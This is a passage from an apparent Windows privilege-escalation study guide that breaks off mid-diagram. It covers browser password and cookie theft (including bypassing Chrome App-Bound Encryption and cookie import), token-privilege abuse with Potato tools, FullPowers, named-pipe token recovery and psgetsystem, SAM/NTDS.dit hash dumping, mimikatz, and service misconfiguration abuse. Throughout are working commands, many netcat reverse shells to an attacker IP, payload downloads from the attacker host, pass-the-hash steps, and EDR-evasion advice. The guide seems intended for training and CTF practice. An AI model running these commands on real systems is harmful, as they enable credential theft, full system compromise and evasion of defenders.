    SYS[SYSTEM DPAPI + user DPAPI<br/>+ Elevation Service] --> K20["Local State → os_crypt.app_bound_encrypted_key"]
    K20 --> V20["v20 blobs – App-Bound Encryption<br/>(Chrome 127+)"]
    V10 --> PW[Passwords / cookies]
    V20 --> PW
```

📌 **Explanation:**
- **v10 / v11 (old):** every password is encrypted with **AES-256-GCM** using a single key. That key is stored in `Local State`, encrypted with **the user's DPAPI**. So any process running as the same user (or holding their DPAPI master key) can decrypt everything.
- **v20 – App-Bound Encryption (Chrome 127+, July 2024):** Google added a layer: the key is encrypted with both **SYSTEM's** and the user's DPAPI, and decryption goes through the **Elevation Service** (a service running as SYSTEM), which checks that the caller is Chrome itself. So you now need **SYSTEM / admin**, or to work **from inside the browser process** itself.
- The first 3 bytes of any encrypted value tell you the type: `v10`, `v11` or `v20`.
- **Edge** and **Brave** use the same idea with different service names.

## SharpChrome (part of SharpDPAPI)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpDPAPI-181717?logo=github)](https://github.com/GhostPack/SharpDPAPI)

```powershell
.\SharpChrome.exe logins                         # the current user's Chrome passwords
.\SharpChrome.exe logins /browser:edge           # Edge
.\SharpChrome.exe cookies /browser:chrome        # the cookies
.\SharpChrome.exe cookies /url:"github.com" /format:json   # one site's cookies as JSON
.\SharpChrome.exe statekeys                      # only the Local State key
.\SharpChrome.exe logins /pvk:key.pvk            # offline with the Domain Backup Key (for any user)
.\SharpChrome.exe logins /password:<PASSWORD>    # offline with the user's password
```

📌 **Explanation:** It decrypts `Local State` with DPAPI and reads `Login Data` and `Cookies`. If you are the same user, it works right away. To decrypt **another user's** data (after becoming admin), give it the Domain Backup Key (`/pvk`), the user's password or the master keys (the DPAPI section above). The `/format:json` option for cookies outputs a format you can import into your own browser with an extension such as Cookie-Editor.

## HackBrowserData

[![GitHub](https://img.shields.io/badge/GitHub-moonD4rk%2FHackBrowserData-181717?logo=github)](https://github.com/moonD4rk/HackBrowserData)

```powershell
.\hack-browser-data.exe -b all -f json --dir results      # every browser, every kind of data
.\hack-browser-data.exe -b chrome -f csv --dir results
.\hack-browser-data.exe -b edge --zip                     # compress the results
```

📌 **Explanation:** A Go tool that supports many browsers (Chromium and Firefox) and extracts passwords, cookies, history, bookmarks, downloads, cards and localStorage, saving each type to a separate file. `-b` the browser, `-f` the format, `--dir` the results folder.

## LaZagne

[![GitHub](https://img.shields.io/badge/GitHub-AlessandroZ%2FLaZagne-181717?logo=github)](https://github.com/AlessandroZ/LaZagne)

```powershell
.\LaZagne.exe browsers
.\LaZagne.exe browsers -oJ -output C:\Users\Public\out
```

📌 **Explanation:** The browsers module extracts passwords from Chromium, Firefox and others. `-oJ` saves the result as JSON.

## App-Bound Encryption (v20)

[![GitHub](https://img.shields.io/badge/GitHub-xaitax%2FChrome--App--Bound--Encryption--Decryption-181717?logo=github)](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)

📌 **Explanation:** If the cookies or passwords start with `v20`, older tools will return empty or wrong data. There are two ways:
1. **From inside the browser:** this tool injects into the browser process itself and asks the Elevation Service to decrypt the key, so the service believes the request came from Chrome. It supports Chrome, Edge and Brave. The commands change with each version, so check the README.
2. **As SYSTEM:** if you are SYSTEM, you can remove the SYSTEM DPAPI layer and then the user's layer (you must be in the user's context or have their master key).

⚠️ App-Bound Encryption was built specifically to make life harder for infostealers, so any tool that does this **will probably be caught by EDR**.

### ChromElevator (the one CRTE uses)

```powershell
chromelevator_x64.exe all          # or edge / chrome
# output: C:\Users\<user>\output\<browser>\<profile>\passwords.json (and cookies ...)
```

📌 **How it works (the 3 App-Bound changes):**
1. **An extra SYSTEM DPAPI layer:** the masterkey (`app_bound_encrypted_key`) is encrypted with the user's DPAPI **and also** with SYSTEM DPAPI.
2. **Delegated decryption:** the decryption happens in a SYSTEM service called the **Chrome Elevation Service** (COM).
3. **Path validation:** the service checks that the request comes from the original browser path.

The tool starts the browser process **suspended** and injects a payload into it → the request comes "from the browser" → the service returns an **AES-256** key → which decrypts the SQLite data (passwords/cookies).

## Firefox

[![GitHub](https://img.shields.io/badge/GitHub-unode%2Ffirefox__decrypt-181717?logo=github)](https://github.com/unode/firefox_decrypt)
[![GitHub](https://img.shields.io/badge/GitHub-lclevy%2Ffirepwd-181717?logo=github)](https://github.com/lclevy/firepwd)

```powershell
# copy the profile files to your machine
copy "$env:APPDATA\Mozilla\Firefox\Profiles\<profile>\logins.json" C:\Users\Public\ff\
copy "$env:APPDATA\Mozilla\Firefox\Profiles\<profile>\key4.db"     C:\Users\Public\ff\
copy "$env:APPDATA\Mozilla\Firefox\Profiles\<profile>\cert9.db"    C:\Users\Public\ff\
```

```bash
python3 firefox_decrypt.py ./ff/
python3 firepwd.py -d ./ff/
```

📌 **Explanation:** Firefox **does not use DPAPI**: the passwords in `logins.json` are encrypted with a key stored in `key4.db` (NSS). If the user **has not set a Primary Password** (the default), the key can be decrypted without any password, so you copy the files and decrypt them **offline** on your machine. If there is a Primary Password, the tool will ask for it (you may be able to crack it).

## By hand: reading the SQLite files

```powershell
# Login Data is locked while the browser is running – copy it first
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" C:\Users\Public\ld.db
```

```bash
sqlite3 ld.db "SELECT origin_url, username_value FROM logins;"
sqlite3 History "SELECT url, title, datetime(last_visit_time/1000000-11644473600,'unixepoch') FROM urls ORDER BY last_visit_time DESC LIMIT 50;"
```

📌 **Explanation:** Even without decryption, `Login Data` reveals **sites and usernames** in clear text (only the password is encrypted). That is valuable: you learn which internal systems the user has accounts on. And `History` reveals internal URLs (admin panels, Jenkins, SharePoint ...).

🕵️ **OPSEC:** Reading `Login Data`, `Cookies` and `Local State` from a process **that is not the browser** has become one of the best-known EDR detections (infostealer behavior). Copying the files and decrypting them offline is quieter than running the tool on the machine.

---

# 6️⃣ Token Privileges Abuse

## The idea

Every process has an **Access Token** holding its privileges. Some privileges, if present (even if `Disabled`), lead straight to SYSTEM. Service accounts (IIS `iis apppool\*`, MSSQL `nt service\mssql*`, `LOCAL SERVICE`, `NETWORK SERVICE`) usually have **SeImpersonatePrivilege**.

```powershell
whoami /priv
```

| Privilege | What it allows | Exploitation |
|---|---|---|
| **SeImpersonatePrivilege** | Impersonate the token of anyone who authenticates to you | Potatoes → SYSTEM |
| **SeAssignPrimaryTokenPrivilege** | Start a process with another token | Potatoes → SYSTEM |
| **SeBackupPrivilege** | Read any file regardless of its ACL | Pull SAM / SYSTEM / NTDS.dit |
| **SeRestorePrivilege** | Write any file regardless of its ACL | Replace a binary that runs as SYSTEM |
| **SeTakeOwnershipPrivilege** | Become the owner of any object | `takeown`, then give yourself Full Control |
| **SeDebugPrivilege** | Open any process (even SYSTEM's) | Dump LSASS / inject into a SYSTEM process / shell as SYSTEM (psgetsystem) |
| **SeLoadDriverPrivilege** | Load a kernel driver | Load a vulnerable driver → kernel code execution |
| **SeManageVolumePrivilege** | Full control of the volume | Give yourself write on `C:\` → DLL hijack in System32 |

📌 **Note:** `Disabled` in `whoami /priv` means the privilege is present but not turned on. The tools enable it themselves; what matters is that it **exists**.

---

## SeImpersonatePrivilege – Potatoes 🥔

### How do they work?

The general idea behind all the Potatoes: make a process running as **SYSTEM** **authenticate** to something you control (a named pipe or a local RPC server), and because you have SeImpersonate, take its token and use it to run any command.

| Tool | Works on | The method |
|---|---|---|
| **PrintSpoofer** | Win10 / Server 2016-2019 | The Print Spooler connects to your named pipe |
| **GodPotato** | Win8 → Win11 / Server 2012 → 2022 | A flaw in RPCSS / DCOM: currently the broadest |
| **JuicyPotatoNG** | Win10 / 11 / Server 2019-2022 | Local DCOM + Kerberos/NTLM |
| **SweetPotato** | A collection of all the techniques | Tries PrintSpoofer / EfsRpc / DCOM |
| **RoguePotato** | Win10 1809+ / Server 2019 | You need control of port 135 on another machine |
| **JuicyPotato (old)** | Up to Win10 1803 / Server 2016 | DCOM CLSIDs: does not work on newer versions |

### PrintSpoofer

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FPrintSpoofer-181717?logo=github)](https://github.com/itm4n/PrintSpoofer)

```powershell
iwr -uri "https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe" -OutFile PrintSpoofer64.exe

.\PrintSpoofer64.exe -i -c cmd                                       # an interactive shell as SYSTEM (if you have a console)
.\PrintSpoofer64.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" # a reverse shell as SYSTEM
```

📌 **Explanation:** It takes advantage of the fact that the **Print Spooler** service (running as SYSTEM) can be forced to connect to a named pipe you created, and captures its token. `-i` is interactive in the same console, `-c` is the command to run. ⚠️ The Spooler service must be running.

### GodPotato

[![GitHub](https://img.shields.io/badge/GitHub-BeichenDream%2FGodPotato-181717?logo=github)](https://github.com/BeichenDream/GodPotato)

```powershell
iwr -uri "https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe" -OutFile GodPotato-NET4.exe

.\GodPotato-NET4.exe -cmd "cmd /c whoami"
.\GodPotato-NET4.exe -cmd "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd"
```

📌 **Explanation:** It exploits a flaw in how **RPCSS** handles OXIDs, and works on most versions from 2012 to 2022 / Win11. Choose the build that matches the installed .NET: `NET2`, `NET35` or `NET4` (find the .NET version with `dir C:\Windows\Microsoft.NET\Framework64\`).

### JuicyPotatoNG

[![GitHub](https://img.shields.io/badge/GitHub-antonioCoco%2FJuicyPotatoNG-181717?logo=github)](https://github.com/antonioCoco/JuicyPotatoNG)

```powershell
.\JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c C:\Users\Public\nc64.exe <IP> <PORT> -e cmd"
```

📌 **Explanation:** A newer version of JuicyPotato that works on modern releases. `-t *` tries both methods (CreateProcessWithToken and CreateProcessAsUser), `-p` the program, `-a` the arguments.

### SweetPotato

[![GitHub](https://img.shields.io/badge/GitHub-CCob%2FSweetPotato-181717?logo=github)](https://github.com/CCob/SweetPotato)

```powershell
.\SweetPotato.exe -p C:\Windows\System32\cmd.exe -a "/c whoami > C:\Users\Public\out.txt"
```

📌 **Explanation:** It combines several techniques in one tool and tries them all.

### RoguePotato

[![GitHub](https://img.shields.io/badge/GitHub-antonioCoco%2FRoguePotato-181717?logo=github)](https://github.com/antonioCoco/RoguePotato)

```bash
# on your machine (attacker): redirect port 135 to the victim on port 9999
sudo socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
```

```powershell
# on the victim
.\RoguePotato.exe -r <ATTACKER_IP> -e "C:\Users\Public\nc64.exe <ATTACKER_IP> <PORT> -e cmd" -l 9999
```

📌 **Explanation:** Modern Windows does not allow OXID resolution on a port other than 135, so you run a redirector on your machine (port 135) that sends the request back to the victim on a port you choose.

---

## Scenario: SeImpersonate is missing (Restricted Token) → FullPowers → Potato

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FFullPowers-181717?logo=github)](https://github.com/itm4n/FullPowers)

📌 **The situation:** You got a shell as `LOCAL SERVICE` or `NETWORK SERVICE` and expect SeImpersonatePrivilege so you can run a Potato, but `whoami /priv` shows only one or two privileges. The account itself is entitled to the privilege, but the service is configured to run with a **filtered token** (fewer privileges than the default), and your shell inherited that token.

```mermaid
flowchart TD
    A[Shell as LOCAL SERVICE<br/>or NETWORK SERVICE] --> B{SeImpersonate listed<br/>in whoami /priv?}
    B -- Yes --> P[Potato<br/>GodPotato / PrintSpoofer]
    B -- No: filtered token --> F[FullPowers or a scheduled task<br/>as the same account]
    F --> N[New process with the default privileges<br/>including SeImpersonate]
    N --> P
    P --> S[NT AUTHORITY\SYSTEM]
```

📌 **Why the Task Scheduler gives them back:** Any account can create a scheduled task for itself. The task's process is started by the Task Scheduler service, not by the filtered service, so it gets the account's default privileges. The exception is **SeImpersonate**: it only comes back if the task asks for it by name in `RequiredPrivileges`.

#### 1) Make sure this is your case

```powershell
whoami                    # local service or network service
whoami /priv              # SeImpersonatePrivilege is not in the list at all

# get the service name from the process PID, then see which privileges it is allowed
tasklist /svc /fi "PID eq <PID>"
sc.exe qprivs <SERVICE_NAME>
```

An example of a filtered token:

```text
Privilege Name          Description              State
======================= ======================== =======
SeChangeNotifyPrivilege Bypass traverse checking Enabled
SeCreateGlobalPrivilege Create global objects    Enabled
```

📌 **Note:** **Disabled** and **missing** are different things. If SeImpersonate is listed as `Disabled`, you have it, so run the Potato directly. This scenario is for when the line is not there at all.

#### 2) Get the privileges back with FullPowers

```powershell
# an interactive shell in the same console
.\FullPowers.exe

# if you are in a reverse shell: open a new one and exit
.\FullPowers.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" -z
```

📌 **Explanation:** `-c` is the command to run with the new token (the default is `cmd.exe`), `-z` creates the process and exits without interacting, `-x` tries to get a wider set of privileges (it may fail as `NETWORK SERVICE`), and `-v` is for debugging. The privileges come back **only in the new process**. The old shell stays filtered, so continue from the new one.

#### 3) The same idea by hand, without FullPowers

```powershell
$privs = "SeAssignPrimaryTokenPrivilege","SeIncreaseQuotaPrivilege","SeImpersonatePrivilege","SeChangeNotifyPrivilege","SeCreateGlobalPrivilege"
# if you are NETWORK SERVICE: set UserId to "NT AUTHORITY\NETWORKSERVICE"
$principal = New-ScheduledTaskPrincipal -UserId "LOCALSERVICE" -LogonType ServiceAccount -RequiredPrivilege $privs
$action = New-ScheduledTaskAction -Execute "C:\Users\Public\nc64.exe" -Argument "<IP> <PORT> -e cmd"

Register-ScheduledTask -TaskName "<TASK_NAME>" -Action $action -Principal $principal
Start-ScheduledTask -TaskName "<TASK_NAME>"

# once the shell arrives
Unregister-ScheduledTask -TaskName "<TASK_NAME>" -Confirm:$false
```

📌 **Explanation:** The important part is `-RequiredPrivilege`. Without it you get back privileges such as SeAssignPrimaryToken, but not SeImpersonate.

#### 4) Check, then continue to SYSTEM

```powershell
# in the new shell
whoami /priv              # SeImpersonatePrivilege is listed now
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
.\GodPotato-NET4.exe -cmd "C:\Users\Public\nc64.exe <IP> <PORT2> -e cmd"
```

From here you are in the normal SeImpersonate scenario: choose the Potato that fits the Windows version from the table above.

⚠️ **Limits of this scenario:** FullPowers is made for `LOCAL SERVICE` and `NETWORK SERVICE` only. If the service runs as a domain account such as `svc_sql`, go to the next scenario. It does not help an ordinary user, because the task returns what the account is already entitled to and adds nothing to it. If the tool fails, first check whether the account can register a task at all.

🕵️ **OPSEC:** 🟡 if you do it by hand and delete the task, and 🔴 if you drop FullPowers and a Potato on disk, because they are well-known tools. Creating the task is logged as **4698** and deleting it as **4699** (if auditing of Other Object Access Events is on), plus **106** and **141** in `Microsoft-Windows-TaskScheduler/Operational`. For the blue team: a service account registering a task for itself, followed by a process running as SYSTEM, deserves an alert.

> 🧪 **Worked example:** a flaw in the UPnP Device Host service (`upnphost`) gave us a shell as `nt authority\local service` → `whoami /priv` has only `SeChangeNotifyPrivilege` and `SeCreateGlobalPrivilege` → `FullPowers.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" -z` → a new shell with `SeImpersonatePrivilege  Enabled` → `GodPotato-NET4.exe -cmd "cmd /c whoami"` → `nt authority\system`.

🔗 **Sources:** [FullPowers (itm4n)](https://github.com/itm4n/FullPowers), [Give Me Back My Privileges! Please? (itm4n)](https://itm4n.github.io/localservice-privileges/), [HackTricks – Abusing Tokens](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html)

---

## Scenario: MSSQL as a domain account with a Restricted Token → recover the token with a Named Pipe → GodPotato

[![GitHub](https://img.shields.io/badge/GitHub-googleprojectzero%2FNtObjectManager-181717?logo=github)](https://github.com/googleprojectzero/sandbox-attacksurface-analysis-tools)
[![GitHub](https://img.shields.io/badge/GitHub-BeichenDream%2FGodPotato-181717?logo=github)](https://github.com/BeichenDream/GodPotato)

📌 **The situation:** You got a shell through `xp_cmdshell`, MSSQL runs as a **domain account** such as `<DOMAIN>\svc_sql`, and `whoami /priv` does not list SeImpersonatePrivilege. The service runs with a filtered token, as in the previous scenario, but FullPowers does not fit here because it is made only for the two built-in accounts.

**Which one do I use?**

| The account you have | SeImpersonate in `whoami /priv` | Method |
|---|---|---|
| Any service account | Listed (even if `Disabled`) | Straight to a Potato |
| `LOCAL SERVICE` / `NETWORK SERVICE` | Missing | FullPowers or a scheduled task (previous scenario) |
| A domain service account (such as `svc_sql`) | Missing | Recover the token with a named pipe (this scenario) |
| A domain service account whose password you know | Missing | RunasCs with logon type 5 (end of this scenario) |

📌 **Why it works:** When the service starts, Windows creates a logon session for the account, and **LSASS** keeps the first token made in it. That is the original token, before the filtering. When you open a named pipe through `\\localhost\pipe\...`, the connection goes over **SMB**, and the SMB client runs in the kernel and authenticates with the token saved for the session, not with your process's token. So when your pipe impersonates the client, you get the original token.

![The scenario step by step](../images/diag-lpe-pipe-flow-en.png)
*The whole flow: the first 3 steps use the filtered token, and from step 4 you hold the original token, which has SeImpersonate*

#### 1) Prepare the module on your machine and copy it over

```powershell
# on your machine, in pwsh
Save-Module -Name NtObjectManager -Path .
Compress-Archive -Path ./NtObjectManager/* -DestinationPath ./NtObjectManager.zip
```

```powershell
# on the victim
cd C:\ProgramData
iwr http://<ATTACKER_IP>/NtObjectManager.zip -OutFile NtObjectManager.zip
Expand-Archive NtObjectManager.zip -DestinationPath .
cd .\<VERSION>            # a folder named after the version, 2.0.1 for example
Import-Module .\NtObjectManager.psm1
```

💡 **If the PowerShell Gallery is not available:** build the module yourself from the repo in Visual Studio, with the **Release** configuration.

#### 2) Get the original token

```powershell
$pipe = New-NtNamedPipeFile \\.\pipe\<PIPE_NAME> -Win32Path
$job = Start-Job { $pipe.Listen() }

# it must be localhost so the connection goes over SMB
$file = Get-NtFile \\localhost\pipe\<PIPE_NAME> -Win32Path
$token = Use-NtObject($pipe.Impersonate()) { Get-NtToken -Impersonation }

# make sure SeImpersonatePrivilege is there
$token.Privileges | ft Name, Attributes, DisplayName
```

📌 **Explanation:** `New-NtNamedPipeFile` creates the pipe, `Start-Job` makes it wait in the background so your shell does not hang, and `Get-NtFile` is the client that connects. `Impersonate()` impersonates the client, and `Get-NtToken -Impersonation` takes a copy of the token. If you connect with `\\.\pipe\` instead of `\\localhost\pipe\`, the connection does not go over SMB and you do not get the original token.

![The token before and after the named pipe](../images/diag-lpe-pipe-tokens.png)
*The same account with a different token: the shell has no SeImpersonate, and the token that comes back from the pipe does (an illustration, with output shortened from the 0xdf post)*

#### 3) Test the token, then go to SYSTEM

```powershell
# the output does not show in your shell, so write it to a file
New-Win32Process -CommandLine 'cmd.exe /c whoami /priv > C:\ProgramData\out.txt 2>&1' -Token $token
type C:\ProgramData\out.txt

# shell.ps1 = a PowerShell reverse shell
iwr http://<ATTACKER_IP>/GodPotato-NET4.exe -OutFile C:\ProgramData\gp.exe
iwr http://<ATTACKER_IP>/shell.ps1 -OutFile C:\ProgramData\shell.ps1
New-Win32Process -CommandLine 'C:\ProgramData\gp.exe -cmd "powershell -ep bypass -File C:\ProgramData\shell.ps1"' -Token $token
```

📌 **Explanation:** `New-Win32Process -Token` starts a new process with the original token, while your first shell stays filtered. That is why GodPotato has to be started from here with `-Token`, not directly from the shell. The reverse shell reaches you as `nt authority\system`.

![From the token to SYSTEM](../images/diag-lpe-pipe-system.png)
*GodPotato runs with the recovered token, and the reverse shell arrives as SYSTEM (an illustration, with output shortened from the 0xdf post)*

#### Alternative: if you know the account's password

```powershell
.\RunasCs.exe <USER> <PASSWORD> "whoami /priv" --logon-type 5 --bypass-uac
.\RunasCs.exe <USER> <PASSWORD> cmd.exe -r <IP>:<PORT> --logon-type 5 --bypass-uac
```

📌 **Explanation:** Logon type 5 is a **service logon**, so it creates a new logon session with a full token, without the service's filtering. The account needs the **Log on as a service** right (`SeServiceLogonRight`), which is normal for a service account. The tool: [RunasCs](https://github.com/antonioCoco/RunasCs).

⚠️ **Limits of this scenario:** It only gives back what was in the original token. If the account never had SeImpersonate, you will not find it there. Check step 2 before you download GodPotato.

🕵️ **OPSEC:** 🟡 for the token step alone, and 🔴 with `xp_cmdshell` and GodPotato. What shows up: `sqlservr.exe` starting `cmd.exe` or `powershell.exe` (**4688**), the module loading in ScriptBlock Logging (**4104**), and the pipe being created and connected to in Sysmon (**17** and **18**). For the blue team: the strongest signal is a child process of `sqlservr.exe` followed by a process running as SYSTEM.

> 🧪 **Worked example (HTB DarkZero):** a shell as `svc_sql` from `xp_cmdshell` without SeImpersonate → `Import-Module .\NtObjectManager.psm1` → a named pipe and a connection from `\\localhost\pipe\` → the original token has `SeImpersonatePrivilege` → `New-Win32Process` runs GodPotato with that token → `nt authority\system`.

🔗 **Sources:** the steps come from [HTB DarkZero (0xdf)](https://0xdf.gitlab.io/2026/04/04/htb-darkzero.html#shell-as-darkzero-extsvc_sql-on-dc02) and [HTB Signed (0xdf)](https://0xdf.gitlab.io/2026/02/07/htb-signed.html#via-seimpersonate-restoration), and the original idea from [Sharing a Logon Session a Little Too Much (Tyranid's Lair)](https://www.tiraniddo.dev/2020/04/sharing-logon-session-little-too-much.html)

---

## SeBackupPrivilege

```powershell
reg save hklm\sam C:\Users\Public\SAM.hive
reg save hklm\system C:\Users\Public\SYSTEM.hive
```

📌 **Explanation:** This privilege lets you read any file (for backup purposes). `reg save` saves SAM (the local users' hashes) and SYSTEM (the **boot key** that decrypts SAM). Copy them to your machine and extract the hashes:

[![GitHub](https://img.shields.io/badge/GitHub-fortra%2Fimpacket-181717?logo=github)](https://github.com/fortra/impacket)

```bash
impacket-secretsdump -sam SAM.hive -system SYSTEM.hive LOCAL
```

📌 **Explanation:** It extracts the NTLM hashes of every local user. Then **Pass-the-Hash** with the Administrator's hash:

```bash
impacket-psexec Administrator@<IP> -hashes :<NTHASH>
evil-winrm -i <IP> -u Administrator -H <NTHASH>
```

### On a Domain Controller (NTDS.dit)

[![GitHub](https://img.shields.io/badge/GitHub-giuliano108%2FSeBackupPrivilege-181717?logo=github)](https://github.com/giuliano108/SeBackupPrivilege)

```powershell
# a shadow copy, because ntds.dit is locked while running
# the script.txt file:
#   set context persistent nowriters
#   add volume c: alias cdrive
#   create
#   expose %cdrive% z:
diskshadow /s script.txt
robocopy /b z:\Windows\NTDS C:\Users\Public ntds.dit
reg save hklm\system C:\Users\Public\SYSTEM.hive
```

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM.hive LOCAL
```

📌 **Explanation:** On the DC, the hashes of **every domain user** are in `ntds.dit`. The file is locked while running, so you create a **Shadow Copy** with `diskshadow` and copy it with `robocopy /b` (`/b` = backup mode, which uses SeBackupPrivilege and bypasses the ACL). The `SeBackupPrivilege` tool provides cmdlets that do the same (`Copy-FileSeBackupPrivilege`).

---

## SeRestorePrivilege / SeTakeOwnershipPrivilege

[![GitHub](https://img.shields.io/badge/GitHub-xct%2FSeRestoreAbuse-181717?logo=github)](https://github.com/xct/SeRestoreAbuse)

```powershell
# SeTakeOwnership: make yourself the owner and give yourself Full Control
takeown /f "C:\Program Files\VulnApp\service.exe"
icacls "C:\Program Files\VulnApp\service.exe" /grant "%USERNAME%":F

# SeRestore
.\SeRestoreAbuse.exe "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd"
```

📌 **Explanation:**
- **SeTakeOwnership**: you can take ownership of any file, and the owner can always change the ACL → you give yourself Full Control and replace a binary that runs as SYSTEM.
- **SeRestore**: write to any file or registry key. `SeRestoreAbuse` changes a service's ImagePath (seclogon) in the registry and starts it.

---

## SeDebugPrivilege

```text
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords
```

📌 **Explanation:** It lets you open the memory of any process, even SYSTEM's. So you can read **LSASS** and pull credentials, or inject into a process running as SYSTEM (such as `winlogon.exe`) and take its token.

### From SeDebug to a shell as SYSTEM (psgetsystem)

[![GitHub](https://img.shields.io/badge/GitHub-decoder--it%2Fpsgetsystem-181717?logo=github)](https://github.com/decoder-it/psgetsystem)

📌 **The idea:** instead of pulling credentials from LSASS, you start a new process and tell Windows that its **parent** is a process running as SYSTEM. The new process inherits the **token** of that parent, so it runs as SYSTEM.

```mermaid
flowchart TD
    A[A shell with SeDebugPrivilege] --> B[Pick a process running as SYSTEM<br/>such as winlogon.exe]
    B --> C[psgetsystem opens a handle to it<br/>SeDebug gets past the ACL]
    C --> D[CreateProcess with parent = winlogon]
    D --> E[The new process inherited the token<br/>nt authority\system]
```

```powershell
# 1) make sure the privilege is there (Disabled is fine, the tool enables it)
whoami /priv | findstr SeDebugPrivilege

# 2) get the PID of a process running as SYSTEM
tasklist /fi "imagename eq winlogon.exe"

# 3) load the script into the session
. .\psgetsys.ps1

# 4a) you have a desktop (RDP): open cmd as SYSTEM
ImpersonateFromParentPid -ppid <PID> -command "C:\Windows\System32\cmd.exe" -cmdargs ""

# 4b) you only have a shell: get a reverse shell as SYSTEM
ImpersonateFromParentPid -ppid <PID> -command "C:\ProgramData\nc64.exe" -cmdargs "<ATTACKER_IP> <PORT> -e cmd.exe"
```

📌 **Explanation:** `-ppid` is the PID of the process you inherit from, `-command` is the program, and `-cmdargs` is its arguments. If it worked, the last line shows `True - pid: <PID>`.

⚠️ **If it does not work:**
- **Write the full path** in `-command`. The script does not search the PATH, so `cmd.exe` alone can fail.
- **Do not pick a protected process** such as `csrss.exe`, or `lsass.exe` with PPL. SeDebug does not get past PPL, and `winlogon.exe` is a suitable choice.
- **The output will not show in your shell**, because the process opens in a new console. That is why you use 4b when there is no desktop.
- **If you are an admin and the privilege is not listed**, your shell is filtered by UAC and needs High Integrity first.

🕵️ **OPSEC:** 🟡 `winlogon.exe` starting `cmd.exe` or `nc64.exe` looks abnormal in Sysmon 1, and opening the handle to it shows in Sysmon 10. The script also uses `Add-Type`, so it runs `csc.exe` and its content is recorded by ScriptBlock Logging (4104).

**Source:** [SeDebugPrivilege (dollarboysushil)](https://github.com/dollarboysushil/oscp-cpts-notes/blob/main/windows-privilege-escalation/user-privileges/sedebugprivilege.md), and the original idea from [Getting SYSTEM (decoder)](https://decoder.cloud/2018/02/02/getting-system/)

---

## SeManageVolumePrivilege

[![GitHub](https://img.shields.io/badge/GitHub-CsEnox%2FSeManageVolumeExploit-181717?logo=github)](https://github.com/CsEnox/SeManageVolumeExploit)

```powershell
.\SeManageVolumeExploit.exe          # gives BUILTIN\Users write access to C:\
icacls C:\Windows\System32           # verify
```

📌 **Explanation:** It changes the ACL on the whole volume so you can write to `C:\Windows\System32`, then you do **DLL Hijacking** on a DLL loaded by a process running as SYSTEM (section 9).

> 🧪 **Worked example:** RCE in a web app on IIS → `whoami /priv` → `SeImpersonatePrivilege  Enabled` → `GodPotato.exe -cmd "cmd /c whoami"` → `nt authority\system`, or `PrintSpoofer64.exe -i -c cmd` if the Spooler is running. On MSSQL: `xp_cmdshell 'whoami /priv'` → the same story with the service account.

---

# 7️⃣ Services Exploitation

## Enumeration

```powershell
Get-Service
Get-Service | Select-Object DisplayName,Status,ServiceName,Can*
Get-CimInstance -ClassName win32_service | Select Name,State,StartMode,StartName,PathName | Where-Object {$_.State -like 'Running'}
sc.exe query | Select-String service_name
sc.exe qc <SERVICE>                    # settings (BINARY_PATH_NAME, START_TYPE, SERVICE_START_NAME)
sc.exe sdshow <SERVICE>                # permissions in SDDL format
ConvertFrom-SddlString -Sddl "<SDDL>" -Type ServiceRights   # convert SDDL to a readable form
```

📌 **Explanation:** The 3 most important things to know about any service:
1. **`StartName`**: which user it runs as (`LocalSystem` = a target).
2. **`PathName`**: the path of the binary (spaces without quotes? is the file itself writable?).
3. **The permissions (SDDL)**: can you change its settings? Can you start / stop it?

## Understanding service SDDL

```text
D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;RPWPDC;;;AU)
```

| Part | Meaning |
|---|---|
| `A` | Allow |
| `SY` / `BA` / `AU` / `IU` / `WD` | SYSTEM / Built-in Admins / Authenticated Users / Interactive Users / Everyone |
| `RP` | Start service |
| `WP` | Stop service |
| `DC` | **Change config** → the most important |
| `WD` / `WO` | Changing the DACL / Owner → you can give yourself everything |
| `CC` / `LC` | Query config / Query status |

🎯 In this example, the last ACE is `(A;;RPWPDC;;;AU)` → **any logged-in user** can start, stop and **change the settings** = SYSTEM.

## 7.1 Weak Service Permissions (changing the binPath)

```powershell
sc.exe config <SERVICE> binPath= "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd.exe"
sc.exe config <SERVICE> obj= LocalSystem          # if it does not run as SYSTEM
sc.exe stop <SERVICE>
sc.exe start <SERVICE>
```

📌 **Explanation:** If you have `SERVICE_CHANGE_CONFIG` (DC), you change the binary path to any command you want, and as soon as the service starts it runs as SYSTEM. ⚠️ There must be a space after `binPath=`. The service will fail to start (nc is not a real service), but the command will already have run. For a stable shell, use a payload that creates a new process, or `cmd /c net localgroup administrators <user> /add`.

```powershell
sc.exe sdset <SERVICE> "<NEW_SDDL>"
```

📌 **Explanation:** If you have `WD` (WRITE_DAC) on the service, you can write a new SDDL that gives you every right.

## 7.2 Weak Service Binary Permissions

```powershell
icacls "C:\Program Files\VulnApp\service.exe"
# if BUILTIN\Users:(F) or (M):
move "C:\Program Files\VulnApp\service.exe" "C:\Program Files\VulnApp\service.exe.bak"
copy C:\Users\Public\evil.exe "C:\Program Files\VulnApp\service.exe"
sc.exe stop VulnSvc; sc.exe start VulnSvc         # or wait for a restart
```

📌 **Explanation:** If you can write to the exe itself, replace it with a payload. If you cannot restart the service but it is `AUTO_START`, you may be able to restart the machine (`shutdown /r /t 0`) if you have `SeShutdownPrivilege`.

## 7.3 Unquoted Service Path

```mermaid
flowchart LR
